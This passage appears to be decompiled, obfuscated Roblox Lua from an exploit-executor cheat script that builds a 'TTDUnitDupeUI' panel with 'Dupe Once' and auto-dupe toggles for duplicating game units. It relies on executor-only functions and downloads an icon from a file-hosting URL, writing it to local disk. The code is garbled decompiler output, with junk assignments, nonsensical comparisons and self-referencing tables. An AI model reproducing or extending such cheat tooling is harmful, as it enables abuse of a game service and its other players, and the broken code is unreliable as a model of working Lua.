                            hX[36], hX[130], hX[126] = hX[124], "\x91\xb1\xf7\x00_\xaa\xfc", "Color3";
                            hX[125] = Env[hX[126]];
                            hX[129] = 32000605502005;
                            hX[128] = 248;
                            hX[126] = "fromRGB";
                            hX[127] = 241;
                            hX[119] = hX[125].fromRGB;
                            hX[126], hX[131] = 238, "\xd4AC\xb6Oh\xec";
                            hX[125] = hX[119](hX[126], hX[127], hX[128]);
                            hX[127], hX[37] = "Color3", hX[125];
                            hX[126] = Env[hX[127]];
                            hX[127] = "fromRGB";
                            hX[119] = hX[126].fromRGB;
                            hX[129], hX[128], hX[127] = 18, 13, 11;
                            hX[126] = hX[119](hX[127], hX[128], hX[129]);
                            hX[38], hX[129] = hX[126], "Enum";
                            hX[128] = Env[hX[129]];
                            hX[127] = hX[128].Font;
                            hX[119] = hX[127].GothamBold;
                            hX[39] = hX[119];
                            hX[133], hX[132] = 6603866295299, "W\xfc^\xd3";
                            hX[129] = hX[35];
                            hX[127][hX[128]] = hX[129];
                            hX[129] = hX[36];
                            hX[127][hX[128]] = hX[129];
                            hX[129], hX[133] = hX[37], 32277957720758;
                            hX[127][hX[128]] = hX[129];
                            hX[129] = "Dupe Once (0)";
                            hX[127][hX[128]] = "Dupe Once (0)";
                            hX[132], hX[133] = "&\x07\x19O\x0c&\x03@l\xec", 12916832704382;
                            hX[134], hX[129] = 22872149469594, hX[38];
                            hX[127][hX[128]] = hX[129];
                            hX[133], hX[132] = 21655664535396, "x\x0e\x90\r\x89\x84v\x90";
                            hX[129] = 10;
                            hX[127][hX[128]] = hX[129];
                            hX[129] = hX[39];
                            hX[127][hX[128]] = hX[129];
                            hX[129] = false;
                            hX[127][hX[128]] = hX[129];
                            hX[129], hX[132] = 0, "\x9f\xd3\x14\xf9\xfb\x97";
                            hX[127][hX[128]] = hX[129];
                            hX[129], hX[132] = 5, "M\xdc8(\xfc\x94";
                            hX[127][hX[128]] = hX[129];
                            hX[129] = hX[25];
                            hX[127][hX[128]] = hX[129];
                            hX[129], hX[133] = "Instance", "cX\x1d";
                            hX[128] = Env[hX[129]];
                            hX[127] = hX[128].new;
                            hX[132] = 21795654592421;
                            hX[128] = hX[127]("UICorner");
                            hX[132], hX[133] = "\xd6W\x92\xacN\xb7$W\xeeMp\xcb", 24407119916133;
                            hX[131] = "UDim";
                            hX[130] = Env[hX[131]];
                            hX[131] = "new";
                            hX[129] = hX[130].new;
                            hX[135], hX[131], hX[132], hX[133], hX[134] = 8494032047987, 0, 8, 31502458435917, "\x05F\xa2\xa6B\x15\x92[\xea.\x95\xe36a|c\x06";
                            hX[130] = hX[129](hX[131], hX[132]);
                            hX[40][hX[127]] = hX[130];
                            hX[131] = 31502458435917;
                            hX[129] = L[hX[33]];
                            hX[40][hX[127]] = hX[129];
                            hX[129] = r50;
                            hX[130] = "MouseButton1Click";
                            hX[127] = hX[129].MouseButton1Click;
                            hX[129] = "Connect";
                            hX[129] = hX[127][hX[129]];
                            hX[130] = function(...)
                                r44 = not r44;
                                v7 = {};
                                if r44 then
                                    o = 1;
                                    G = UDim2.new(o, -17, 0.5, -7);
                                    if G then
                                        o = z;
                                        v7.Position = o;
                                        if r44 then
                                            f = Color3.fromRGB(11, 13, 18);
                                            if f then
                                                g = o;
                                                v7.BackgroundColor3 = g;
                                                r42(L[hX[19]], v7);
                                                v10, v9 = r42, r50;
                                                v11 = {};
                                                if r44 then
                                                    K = Color3.fromRGB(238, 241, 248);
                                                    if K then
                                                        n = c;
                                                        v11.BackgroundColor3 = n;
                                                        v13 = {};
                                                        y(g, v11);
                                                        x, v12 = L[hX[14]], r42;
                                                        if r44 then
                                                            a = 238;
                                                            H = Color3.fromRGB(a, 241, 248);
                                                            if H then
                                                                a = u;
                                                                v13.Color = a;
                                                                i(n, v13);
                                                                return;
                                                            end;
                                                        end;
                                                        v13.Color = Color3.fromRGB(58, 64, 82);
                                                        v12(x, v13);
                                                        return;
                                                    end;
                                                end;
                                                S = Color3.fromRGB(26, 29, 38);
                                                v11.BackgroundColor3 = S;
                                                v10(v9, v11);
                                                v12, x, v13 = r42, L[hX[14]], {};
                                                if r44 then
                                                    v16 = 238;
                                                    H = Color3.fromRGB(v16, 241, 248);
                                                    if H then
                                                        v16 = Y;
                                                        v13.Color = v16;
                                                        v15(S, v13);
                                                        return;
                                                    end;
                                                end;
                                                v13.Color = Color3.fromRGB(58, 64, 82);
                                                v12(x, v13);
                                                return;
                                            end;
                                        end;
                                        Q1 = Color3.fromRGB(168, 174, 190);
                                        v7.BackgroundColor3 = Q1;
                                        r42(L[hX[19]], v7);
                                        v11, v10 = {}, r42;
                                        v9 = r50;
                                        if r44 then
                                            K = Color3.fromRGB(238, 241, 248);
                                            if K then
                                                X1 = T1;
                                                v11.BackgroundColor3 = X1;
                                                D1(Q1, v11);
                                                v13, v12 = {}, r42;
                                                x = L[hX[14]];
                                                if r44 then
                                                    y1 = 238;
                                                    H = Color3.fromRGB(y1, 241, 248);
                                                    if H then
                                                        y1 = b1;
                                                        v13.Color = y1;
                                                        F1(X1, v13);
                                                        return;
                                                    end;
                                                end;
                                                v13.Color = Color3.fromRGB(58, 64, 82);
                                                v12(x, v13);
                                                return;
                                            end;
                                        end;
                                        q1 = Color3.fromRGB(26, 29, 38);
                                        v11.BackgroundColor3 = q1;
                                        v10(v9, v11);
                                        v12 = r42;
                                        x, v13 = L[hX[14]], {};
                                        if r44 then
                                            R1 = 238;
                                            H = Color3.fromRGB(R1, 241, 248);
                                            if H then
                                                R1 = Z1;
                                                v13.Color = R1;
                                                m1(q1, v13);
                                                return;
                                            end;
                                        end;
                                        v13.Color = Color3.fromRGB(58, 64, 82);
                                        v12(x, v13);
                                        return;
                                    end;
                                end;
                                G = UDim2.new(0, 3, 0.5, -7);
                                if r44 then
                                    f = Color3.fromRGB(11, 13, 18);
                                    if f then
                                        B1 = h1;
                                        v7.BackgroundColor3 = B1;
                                        r42(L[hX[19]], v7);
                                        v9 = r50;
                                        v11, v10 = {}, r42;
                                        if r44 then
                                            K = Color3.fromRGB(238, 241, 248);
                                            if K then
                                                U1 = p1;
                                                v11.BackgroundColor3 = U1;
                                                f1(B1, v11);
                                                v12 = r42;
                                                v13 = {};
                                                x = L[hX[14]];
                                                if r44 then
                                                    M1 = 238;
                                                    H = Color3.fromRGB(M1, 241, 248);
                                                    if H then
                                                        M1 = J1;
                                                        v13.Color = M1;
                                                        I1(U1, v13);
                                                        return;
                                                    end;
                                                end;
                                                v13.Color = Color3.fromRGB(58, 64, 82);
                                                v12(x, v13);
                                                return;
                                            end;
                                        end;
                                        v1 = Color3.fromRGB(26, 29, 38);
                                        v11.BackgroundColor3 = v1;
                                        v10(v9, v11);
                                        v12 = r42;
                                        x, v13 = L[hX[14]], {};
                                        if r44 then
                                            G1 = 238;
                                            H = Color3.fromRGB(G1, 241, 248);
                                            if H then
                                                G1 = l1;
                                                v13.Color = G1;
                                                d1(v1, v13);
                                                return;
                                            end;
                                        end;
                                        v13.Color = Color3.fromRGB(58, 64, 82);
                                        v12(x, v13);
                                        return;
                                    end;
                                end;
                                f = Color3.fromRGB(168, 174, 190);
                                x1 = Color3.fromRGB(168, 174, 190);
                                v7.BackgroundColor3 = x1;
                                r42(L[hX[19]], v7);
                                v10 = r42;
                                v9, v11 = r50, {};
                                if r44 then
                                    K = Color3.fromRGB(238, 241, 248);
                                    if K then
                                        c1 = g1;
                                        v11.BackgroundColor3 = c1;
                                        V1(x1, v11);
                                        v12 = r42;
                                        v13 = {};
                                        x = L[hX[14]];
                                        if r44 then
                                            W1 = 238;
                                            H = Color3.fromRGB(W1, 241, 248);
                                            if H then
                                                W1 = n1;
                                                v13.Color = W1;
                                                o1(c1, v13);
                                                return;
                                            end;
                                        end;
                                        v13.Color = Color3.fromRGB(58, 64, 82);
                                        v12(x, v13);
                                        return;
                                    end;
                                end;
                                K = Color3.fromRGB(26, 29, 38);
                                u1 = Color3.fromRGB(26, 29, 38);
                                v11.BackgroundColor3 = u1;
                                v10(v9, v11);
                                v12 = r42;
                                x, v13 = L[hX[14]], {};
                                if r44 then
                                    s1 = 238;
                                    H = Color3.fromRGB(s1, 241, 248);
                                    if H then
                                        s1 = S1;
                                        v13.Color = s1;
                                        k1(u1, v13);
                                        return;
                                    end;
                                end;
                                v10, K, v9, H = nil, nil, nil, Color3.fromRGB(58, 64, 82);
                                v13.Color = H;
                                v12(x, v13); 
                            end;
                            hX[129] = hX[129](hX[127], hX[130]);
                            hX[129] = L[hX[33]];
                            hX[130] = "MouseButton1Click";
                            hX[127] = hX[129].MouseButton1Click;
                            hX[129] = "Connect";
                            hX[130] = function(...)
                                r45 = r45 + 1;
                                y = L[hX[33]];
                                y.Text = "Dupe Once (" .. tostring(r45) .. ")"; 
                            end;
                            hX[135], hX[129] = 18215731700002, hX[127][hX[129]];
                            hX[129] = hX[129](hX[127], hX[130]);
                            hX[129] = L[hX[20]];
                            hX[130] = "MouseButton1Click";
                            hX[127] = hX[129].MouseButton1Click;
                            hX[129] = "Connect";
                            hX[129] = hX[127][hX[129]];
                            hX[130] = function(...)
                                D = not r43;
                                r43 = D;
                                y = L[hX[20]];
                                D = D;
                                D = D;
                                y.Text = r43 and "Auto: ON" or r16[v11];
                                v7 = {};
                                if r43 then
                                    v13 = 238;
                                    v12 = Color3.fromRGB(v13, 241, 248);
                                    if v12 then
                                        v13 = x;
                                        v7.BackgroundColor3 = v13;
                                        if r43 then
                                            f = Color3.fromRGB(11, 13, 18);
                                            if f then
                                                H = v13;
                                                v7.TextColor3 = H;
                                                v11 = {};
                                                r42(L[hX[20]], v7);
                                                v9, v10 = L[hX[27]], r42;
                                                if r43 then
                                                    g = 238;
                                                    K = Color3.fromRGB(g, 241, 248);
                                                    if K then
                                                        g = o;
                                                        v11.Color = g;
                                                        y(H, v11);
                                                        return;
                                                    end;
                                                end;
                                                v11.Color = Color3.fromRGB(54, 60, 78);
                                                v10(v9, v11);
                                                return;
                                            end;
                                        end;
                                        i = Color3.fromRGB(210, 215, 228);
                                        v7.TextColor3 = i;
                                        r42(L[hX[20]], v7);
                                        v10 = r42;
                                        v11, v9 = {}, L[hX[27]];
                                        if r43 then
                                            v15 = 238;
                                            K = Color3.fromRGB(v15, 241, 248);
                                            if K then
                                                v15 = P;
                                                v11.Color = v15;
                                                z(i, v11);
                                                return;
                                            end;
                                        end;
                                        v11.Color = Color3.fromRGB(54, 60, 78);
                                        v10(v9, v11);
                                        return;
                                    end;
                                end;
                                v12 = Color3.fromRGB(22, 25, 34);
                                v7.BackgroundColor3 = v12;
                                if r43 then
                                    f = Color3.fromRGB(11, 13, 18);
                                    if f then
                                        v17 = a;
                                        v7.TextColor3 = v17;
                                        r42(L[hX[20]], v7);
                                        v10 = r42;
                                        v11, v9 = {}, L[hX[27]];
                                        if r43 then
                                            Y = 238;
                                            K = Color3.fromRGB(Y, 241, 248);
                                            if K then
                                                Y = D1;
                                                v11.Color = Y;
                                                n(v17, v11);
                                                return;
                                            end;
                                        end;
                                        v11.Color = Color3.fromRGB(54, 60, 78);
                                        v10(v9, v11);
                                        return;
                                    end;
                                end;
                                f = Color3.fromRGB(210, 215, 228);
                                w = f;
                                v7.TextColor3 = w;
                                v11 = {};
                                r42(L[hX[20]], v7);
                                v10 = r42;
                                v9 = L[hX[27]];
                                if r43 then
                                    T1 = 238;
                                    K = Color3.fromRGB(T1, 241, 248);
                                    if K then
                                        T1 = F1;
                                        v11.Color = T1;
                                        s(w, v11);
                                        return;
                                    end;
                                end;
                                K = Color3.fromRGB(54, 60, 78);
                                v11.Color = K;
                                v10(v9, v11); 
                            end;
                            hX[129] = hX[129](hX[127], hX[130]);
                            hX[129] = r46;
                            hX[130] = function(...)
                                D = r47;
                                D.Position = r46.Position;
                                D = r46;
                                D.Visible = false;
                                D = r47;
                                D.Visible = true; 
                            end;
                            hX[127] = function(arg1_10, arg2_10, arg3_10, ...)
                                r51 = arg2_10;
                                r52 = arg3_10;
                                r53 = false;
                                r54 = false;
                                D = arg1_10.InputBegan;
                                D.Connect(D, function(arg1_11, ...)
                                    v1 = arg1_11;
                                    if v1.UserInputType ~= Enum.UserInputType.MouseButton1 then
                                        if v1.UserInputType ~= Enum.UserInputType.Touch then
                                            return;
                                        end;
                                    end;
                                    r53 = true;
                                    r54 = false;
                                    r55 = v1.Position;
                                    r56 = r51.Position; 
                                end);
                                D = r33.InputEnded;
                                D.Connect(D, function(arg1_12, ...)
                                    v1 = arg1_12;
                                    if v1.UserInputType ~= Enum.UserInputType.MouseButton1 then
                                        if v1.UserInputType ~= Enum.UserInputType.Touch then
                                            return;
                                        end;
                                    end;
                                    if r53 then
                                        r53 = false;
                                        if not r54 then
                                            if r52 then
                                                r52();
                                            end;
                                        end;
                                    end; 
                                end);
                                D = r33.InputChanged;
                                D.Connect(D, function(arg1_13, ...)
                                    v1 = arg1_13;
                                    if r53 then
                                        if r55 then
                                            if r56 then
                                                if v1.UserInputType ~= Enum.UserInputType.MouseMovement then
                                                    if arg1_13.UserInputType ~= Enum.UserInputType.Touch then
                                                        return;
                                                    end;
                                                end;
                                                Z = v1.Position - r55;
                                                if 6 < "Magnitude" then
                                                    L[v10] = true;
                                                end;
                                                y = r51;
                                                y.Position = UDim2.new(0.5, r56.X.Offset + "X", 0.5, r56.Y.Offset + "Y");
                                            end;
                                        end;
                                    end; 
                                end); 
                            end;
                            hX[131] = function(...)
                                D = r46;
                                D.Position = r47.Position;
                                D = r47;
                                D.Visible = false;
                                D = r46;
                                D.Visible = true; 
                            end;
                            hX[41] = hX[127];
                            hX[127] = hX[41](a1, hX[129], hX[130]);
                            hX[129] = r47;
                            hX[130] = r47;
                            hX[127] = hX[41](hX[129], hX[130], hX[131]);
                            return;
                        else
                            hX[34] = B1.WaitForChild(B1, "PlayerGui");
                        end;
                    end;
                end;
                hX[131], hX[129] = "pcall", true;
                hX[130] = Env[hX[131]];
                hX[132] = function(...)
                    v1 = Instance.new("Folder");
                    v1.Parent = r38;
                    v1.Destroy(v1);
                    return r38; 
                end;
                hX[131] = hX[130](hX[132]);
                hX[127] = hX[131];
                if hX[131] then
                    hX[130] = r38;
                    hX[127] = hX[130];
                end;
                B1 = hX[127];
                hX[129], hX[130] = B1, hX[129];
                if B1 then
                    hX[131], B1, D = "ipairs", hX[129], hX[130];
                    hX[134] = {
                        B1,
                        B1.WaitForChild(B1, "PlayerGui")
                    };
                    hX[130] = Env[hX[131]];
                    hX[135] = {
                        hX[130](hX[134])
                    };
                    hX[131], hX[133], hX[132] = hX[135][1], hX[135][3], hX[135][2];
                    hX[133], hX[134] = hX[131](hX[132], hX[133]);
                    while hX[133] do
                        hX[136] = hX[130];
                        hX[130], hX[135] = hX[133], hX[134];
                        if hX[134] then
                            hX[142], hX[137], hX[143] = "\xeb\xf6\x17\xfb\xdb\xe9p\x03F\xcb \xd20", "FindFirstChild", 5006361315611;
                            hX[137] = hX[134][hX[137]];
                            hX[137] = hX[137](hX[134], "TTDUnitDupeUI");
                        end;
                        D = hX[136];
                        if hX[135] then
                            hX[140], hX[141] = "\xa3\xee\xcclѶ\xe9\x81\xc4!%E*", 27059402879288;
                            hX[135] = hX[134].TTDUnitDupeUI;
                            hX[136] = "Destroy";
                            hX[136] = hX[135][hX[136]];
                            hX[136] = hX[136](hX[135]);
                        end;
                        hX[130], hX[134] = nil, nil; 
                    end;
                    hX[164], hX[132] = 22350734469287, "Instance";
                    hX[131] = Env[hX[132]];
                    hX[137], hX[136], hX[157] = 34816389742420, "E\xbb\x03", 34814331109203;
                    hX[130] = hX[131].new;
                    hX[136] = 27061052240185;
                    hX[131] = hX[130]("TextButton");
                    p1 = hX[131];
                    hX[145], hX[136] = 15723051834521, "1\xd5\xeb\xf8.\xa1\xed\xd7\xf3\xe4\xd8~";
                    hX[137], hX[170] = 5083014580542, 2081624081353;
                    p1[hX[130]] = "InputBlocker";
                    hX[135] = "\xc86\x87m";
                    hX[136], hX[153] = 19852843197468, 8770128138227;
                    hX[134] = "UDim2";
                    hX[133] = Env[hX[134]];
                    hX[137] = 28174751396671;
                    hX[134] = "new";
                    hX[132] = hX[133].new;
                    hX[150], hX[176], hX[134], hX[137], hX[135], hX[136] = "Z=!\x1ez\r ", 21944539998186, 1, 0, 0, 1;
                    hX[133] = hX[132](hX[134], hX[135], hX[136], hX[137]);
                    p1[hX[130]] = hX[133];
                    hX[135], hX[136] = ";I%\x7f(>\x00\xc7.\xcb,\xeb\xb4V\xd6.\x92{\x87\x9d\x03\xc8", 14480169802326;
                    hX[144], hX[137] = 26052285902691, 15773938392241;
                    hX[135], hX[132] = "\xdb\xe0\xf6\x87", 1;
                    p1[hX[130]] = hX[132];
                    hX[132] = "";
                    p1[hX[130]] = "";
                    hX[132], hX[135], hX[138] = false, "\xb7\xff`\x7fd", 5543462373909;
                    p1[hX[130]] = hX[132];
                    hX[140] = 12299135620703;
                    hX[132], hX[137] = true, "|\x83V";
                    p1[hX[130]] = hX[132];
                    hX[156], hX[135] = "\xeb/\x1a.\x1f\x8d0", "N_\xf7\xa5\x86\x83";
                    hX[132] = 1;
                    p1[hX[130]] = hX[132];
                    hX[133] = "Instance";
                    hX[132] = Env[hX[133]];
                    hX[130] = hX[132].new;
                    hX[135] = "Enum";
                    hX[132] = hX[130]("ScreenGui");
                    U1 = hX[132];
                    hX[134] = Env[hX[135]];
                    hX[133] = hX[134].ZIndexBehavior;
                    hX[139], hX[138] = 25708395261635, "r\xe2F\x99\x92\xa3 ";
                    hX[130] = hX[133].Sibling;
                    hX[200], hX[138], hX[139] = 3179546019272, 29119100040439, 28771917509717;
                    U1[hX[133]] = "TTDUnitDupeUI";
                    hX[134] = false;
                    U1[hX[133]] = hX[134];
                    hX[137], hX[138] = "qs\xee\xaf\x07\x8e\x07\xe6G\xf45k", 24364744617041;
                    hX[134] = 999999;
                    U1[hX[133]] = hX[134];
                    hX[134] = hX[130];
                    U1[hX[133]] = hX[134];
                    hX[142], hX[138] = "I|\xab", 13365643237455;
                    hX[137], hX[138], hX[134] = "\xd8\xcf\xef[f\x88", 33036835847191, B1;
                    U1[hX[133]] = hX[134];
                    hX[133] = "Parent";
                    hX[134] = U1;
                    p1[hX[133]] = hX[134];
                    hX[133] = function(arg1_14, arg2_14, arg3_14, ...)
                        Instance.new("UIStroke");
                        y = arg2_14;
                        f.Color = y;
                        D = "Thickness";
                        f[D] = arg3_14 or 1;
                        f.ApplyStrokeMode = Enum.ApplyStrokeMode.Border;
                        f.Parent = arg1_14; 
                    end;
                    L[hX[42]] = hX[133];
                    hX[133] = function(arg1_15, arg2_15, arg3_15, ...)
                        Instance.new("UIPadding");
                        D = "PaddingLeft";
                        f[D] = UDim.new(0, arg2_15 or 6);
                        f.PaddingRight = UDim.new(0, arg3_15 or 6);
                        f.Parent = arg1_15; 
                    end;
                    hX[134] = false;
                    r41 = hX[133];
                    hX[135] = 0;
                    hX[133] = function(arg1_16, arg2_16, ...)
                        D = r40;
                        y = D.Create(D, arg1_16, TweenInfo.new(.14, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), arg2_16);
                        y.Play(y); 
                    end;
                    r42 = hX[133];
                    hX[133] = false;
                    r43 = hX[133];
                    hX[138] = "Instance";
                    r44 = hX[134];
                    r45 = hX[135];
                    hX[137] = Env[hX[138]];
                    hX[136] = hX[137].new;
                    hX[141] = 19258516628231;
                    hX[137] = hX[136]("Frame");
                    r46 = hX[137];
                    hX[139] = "UDim2";
                    hX[138] = Env[hX[139]];
                    hX[146], hX[143] = 13193244563455, "\x1b+\xefK\x93\x11\xbf\x16\x80\xf2";
                    hX[142] = 26052285902691;
                    hX[139] = "fromOffset";
                    hX[136] = hX[138].fromOffset;
                    hX[165], hX[140], hX[139] = 21003386496564, 248, 320;
                    hX[138] = hX[136](hX[139], hX[140]);
                    hX[140] = "UDim2";
                    hX[139] = Env[hX[140]];
                    hX[143] = 15723051834521;
                    hX[140] = "new";
                    hX[145], hX[148] = "\xd9\xd8\x1b;%\x98\xdf", "Z\xbe$";
                    hX[136] = hX[139].new;
                    hX[143], hX[140], hX[162], hX[142], hX[141] = -124, 0.5, ";\xb1\x1f", 0.5, -160;
                    hX[139] = hX[136](hX[140], hX[141], hX[142], hX[143]);
                    hX[141] = "Color3";
                    hX[140] = Env[hX[141]];
                    hX[141] = "fromRGB";
                    hX[142], hX[143] = 11, 14;
                    hX[136] = hX[140].fromRGB;
                    hX[145], hX[141] = "\x08\x814\xfc", 10;
                    hX[140] = hX[136](hX[141], hX[142], hX[143]);
                    hX[199] = "\x1f\xf3\xc9";
                    hX[145], hX[142] = "\x95*=\xd9\xd2\x05\xce\x04", hX[138];
                    hX[136][hX[141]] = hX[142];
                    hX[142], hX[146], hX[145] = hX[139], 2373617075281, "Zخ:\xc0.y/\xb6o\x7f\x15\x0b\x80K\x9a";
                    hX[136][hX[141]] = hX[142];
                    hX[142], hX[145], hX[151], hX[146] = hX[140], "*\xc6\x1a\x9e\xc1\x90\xdd\xfe\xdbdh\x13{\\\x14", 1295404008027, 24754692549895;
                    hX[136][hX[141]] = hX[142];
                    hX[142] = 0;
                    hX[136][hX[141]] = hX[142];
                    hX[146], hX[145] = 7764436028959, "\xe66\xc4\xe5\xc5L";
                    hX[142] = true;
                    hX[136][hX[141]] = hX[142];
                    hX[145], p1 = "l\x82\x91\xb2\x02\xea", nil;
                    hX[142] = 2;
                    hX[136][hX[141]] = hX[142];
                    hX[142] = U1;
                    hX[136][hX[141]] = hX[142];
                    hX[146], hX[142] = "%\x8a\\", "Instance";
                    hX[141] = Env[hX[142]];
                    hX[136] = hX[141].new;
                    hX[145] = 1636519052026;
                    hX[141] = hX[136]("UICorner");
                    hX[146], hX[145], hX[149], x1 = 34101037055495, "\xec\x07\x1b\x8f\xe4\x12-\x8ahb\rI", 10427651412727, hX[141];
                    hX[144] = "UDim";
                    hX[143] = Env[hX[144]];
                    hX[147] = 10427651412727;
                    hX[144] = "new";
                    hX[146], hX[145] = 5952376228563, 12;
                    hX[142] = hX[143].new;
                    hX[158], hX[144] = 14369898043939, 0;
                    hX[143] = hX[142](hX[144], hX[145]);
                    x1[hX[136]] = hX[143];
                    hX[142] = r46;
                    x1[hX[136]] = hX[142];
                    hX[146] = "Color3";
                    hX[136] = L[hX[42]];
                    hX[143] = r46;
                    hX[145] = Env[hX[146]];
                    hX[148] = 64;
                    hX[146] = "fromRGB";
                    hX[144] = hX[145].fromRGB;
                    hX[147], hX[146] = 52, 48;
                    hX[145] = hX[144](hX[146], hX[147], hX[148]);
                    hX[150], hX[144] = 26029188198232, 1.25;
                    hX[142] = hX[136](hX[143], hX[145], hX[144]);
                    hX[143], hX[147], hX[148] = "Instance", "\x0cؙ", 22290079737995;
                    hX[142] = Env[hX[143]];
                    hX[136] = hX[142].new;
                    hX[197], hX[177] = 32593548491593, "\xae\xb6\x95";
                    hX[142] = hX[136]("ImageButton");
                    hX[144] = "UDim2";
                    r47 = hX[142];
                    hX[143] = Env[hX[144]];
                    hX[147] = 12698530518809;
                    hX[144] = "fromOffset";
                    hX[136] = hX[143].fromOffset;
                    hX[144], hX[145] = 44, 44;
                    hX[143] = hX[136](hX[144], hX[145]);
                    hX[144] = r46;
                    hX[214], hX[149] = 29834690803268, "\x06W\xef\x1b\xaf\x89L\xfb";
                    hX[148] = 26029188198232;
                    hX[146] = "Color3";
                    hX[136] = hX[144].Position;
                    hX[145] = Env[hX[146]];
                    hX[146] = "fromRGB";
                    hX[144] = hX[145].fromRGB;
                    hX[146], hX[148], hX[147] = 14, 22, 16;
                    hX[145] = hX[144](hX[146], hX[147], hX[148]);
                    hX[148] = "Enum";
                    hX[147] = Env[hX[148]];
                    hX[146] = hX[147].ScaleType;
                    hX[144] = hX[146].Crop;
                    hX[148] = hX[143];
                    hX[146][hX[147]] = hX[148];
                    hX[153], hX[152], hX[151], hX[166] = 16162459770214, 25927392259881, "\"\xc0\x8cùٽ/", "\x1b1<\xdf";
                    hX[152], hX[148], hX[167] = 77730005028, hX[136], 19171451544287;
                    hX[146][hX[147]] = hX[148];
                    hX[148] = hX[145];
                    hX[146][hX[147]] = hX[148];
                    hX[148], hX[151], hX[152] = hX[144], "IL(\xab\x80Tc\xa5\xb9^\xb7>H\xb8\xee", 18895070667358;
                    hX[146][hX[147]] = hX[148];
                    hX[152], hX[154] = 13830880287016, "\xa3R?";
                    hX[151], hX[148] = "\xae\x13\xc4\xce9\xc7\x7f\x82\xa5@\x1b\xd6m\xe0O", false;
                    hX[146][hX[147]] = hX[148];
                    hX[152], hX[148] = 16928050421450, 0;
                    hX[146][hX[147]] = hX[148];
                    hX[152], hX[148] = 2969215190374, true;
                    hX[146][hX[147]] = hX[148];
                    hX[189], hX[151], hX[148], hX[152] = 26841146011858, "\xef\xeb0գ\x91", false, 4698794084492;
                    hX[146][hX[147]] = hX[148];
                    hX[148] = 30;
                    hX[146][hX[147]] = hX[148];
                    hX[152], hX[148] = "\xecC\xf1", U1;
                    hX[146][hX[147]] = hX[148];
                    hX[155], hX[148] = 18536076845495, "Instance";
                    hX[147] = Env[hX[148]];
                    hX[146] = hX[147].new;
                    hX[152], hX[153] = "YP\xbb?\x84\xbb\xac3", 24338625408069;
                    hX[147] = hX[146]("UICorner");
                    hX[151] = "\x8a\x88ܩz\x0cFV!4\xfd\xe2";
                    k1, hX[152] = hX[147], 27049895063860;
                    hX[150] = "UDim";
                    hX[149] = Env[hX[150]];
                    hX[153] = 18536076845495;
                    hX[150] = "new";
                    hX[148] = hX[149].new;
                    hX[152], hX[150], hX[151] = 13908945852748, 0, 999;
                    hX[149] = hX[148](hX[150], hX[151]);
                    k1[hX[146]] = hX[149];
                    hX[152] = "Color3";
                    hX[148] = r47;
                    k1[hX[146]] = hX[148];
                    hX[146] = L[hX[42]];
                    hX[149] = r47;
                    hX[151] = Env[hX[152]];
                    hX[152] = "fromRGB";
                    hX[154] = 108;
                    hX[150] = hX[151].fromRGB;
                    hX[152], hX[153] = 82, 88;
                    hX[151] = hX[150](hX[152], hX[153], hX[154]);
                    hX[150] = 1.5;
                    hX[148] = hX[146](hX[149], hX[151], hX[150]);
                    hX[157], hX[155], hX[154], hX[153], hX[149] = "\x06\xb2\xc72", 25254584987120, 18762157679136, "7\xa0\x9a", "Instance";
                    hX[148] = Env[hX[149]];
                    hX[146] = hX[148].new;
                    hX[156], hX[154], hX[172], hX[153] = 20398676731162, 15453233077275, 15215538199469, "be\x86\x87\xe1\x18\xf9Yr";
                    hX[148] = hX[146]("TextLabel");
                    r48 = hX[148];
                    hX[169], hX[150], hX[154] = 18725767815695, "UDim2", "\x9c\xf0H\xa1\x1c\xbc8ѷ";
                    hX[149] = Env[hX[150]];
                    hX[151] = 1;
                    hX[146] = hX[149].fromScale;
                    hX[150] = 1;
                    hX[149] = hX[146](hX[150], hX[151]);
                    hX[151], hX[155] = "Color3", "~G\x14\x19}.\x01";
                    hX[150] = Env[hX[151]];
                    hX[154] = 20398676731162;
                    hX[153] = 250;
                    hX[152] = 246;
                    hX[146] = hX[150].fromRGB;
                    hX[151] = 244;
                    hX[150] = hX[146](hX[151], hX[152], hX[153]);
                    hX[153] = "Enum";
                    hX[152] = Env[hX[153]];
                    hX[151] = hX[152].Font;
                    hX[203], hX[157] = 23134488750612, 497864311015;
                    hX[146] = hX[151].GothamBold;
                    hX[157], hX[156] = 26351052959726, "\x91\xd7?7";
                    hX[192], hX[156], hX[157] = 1316118512228, "\x99\xe9\xc8bq\xbe\xe5늼\r\xf7<̣Y#3h\x91D\x18", 15665302051966;
                    hX[153] = hX[149];
                    hX[151][hX[152]] = hX[153];
                    hX[153] = 1;
                    hX[151][hX[152]] = hX[153];
                    hX[156], hX[157] = "\x0f\x92!*", 22787944049011;
                    hX[153] = "TTD";
                    hX[151][hX[152]] = "TTD";
                    hX[157], hX[156] = 28363832570775, "\xab\x96\x01xQ\x98k?\x8f>";
                    hX[157], hX[163], hX[156], hX[158], hX[153] = 13632760142028, 26361189101555, "\x85A\x9aS\xbe\xf8\xaf\x1b", 27255899943316, hX[150];
                    hX[151][hX[152]] = hX[153];
                    hX[153] = 11;
                    hX[151][hX[152]] = hX[153];
                    hX[157], hX[156], hX[153] = 1949588620171, "\xaa31rig", hX[146];
                    hX[151][hX[152]] = hX[153];
                    hX[153], hX[156], hX[157] = 31, "k\x0f\x1fu-n", 1207063986738;
                    hX[151][hX[152]] = hX[153];
                    hX[155] = 1207063986738;
                    hX[153] = r47;
                    hX[151][hX[152]] = hX[153];
                    hX[153] = "task";
                    hX[152] = Env[hX[153]];
                    hX[153] = "spawn";
                    hX[151] = hX[152].spawn;
                    hX[153] = function(...)
                        pcall(function(...)
                            local m = {
                                m[1],
                                m[2],
                                m[3],
                                m[4]
                            };
                            D = Env[y];
                            v1 = not (type(getcustomasset) ~= "function") and getcustomasset or not (type(getsynasset) ~= "function");
                            if v1 then
                                y = type(writefile) == "function";
                            end;
                            if v1 then
                                D = game;
                                Z = D.HttpGet(D, "https://files.catbox.moe/nzxdlh.png");
                                if type(Z) == "string" and #Z > 0 then
                                    writefile("TTDUnitDupe_MiniIcon.png", Z);
                                    v7 = (v7 and getcustomasset or not (type(getsynasset) ~= "function"))("TTDUnitDupe_MiniIcon.png");
                                    if type(v7) == "string" then
                                        if v7 ~= "" then
                                            if L[m[3]].Parent then
                                                D = L[m[3]];
                                                f = v1("TTDUnitDupe_MiniIcon.png");
                                                D.Image = f;
                                                D = L[m[4]];
                                                D.Visible = false;
                                            end;
                                        end;
                                    end;
                                end;
                            end; 
                        end); 
                    end;
                    hX[152] = hX[151](hX[153]);
                    hX[153], hX[158] = "Instance", 14071059159448;
                    hX[152] = Env[hX[153]];
                    hX[161], hX[193] = 33181728619611, 11328742134939;
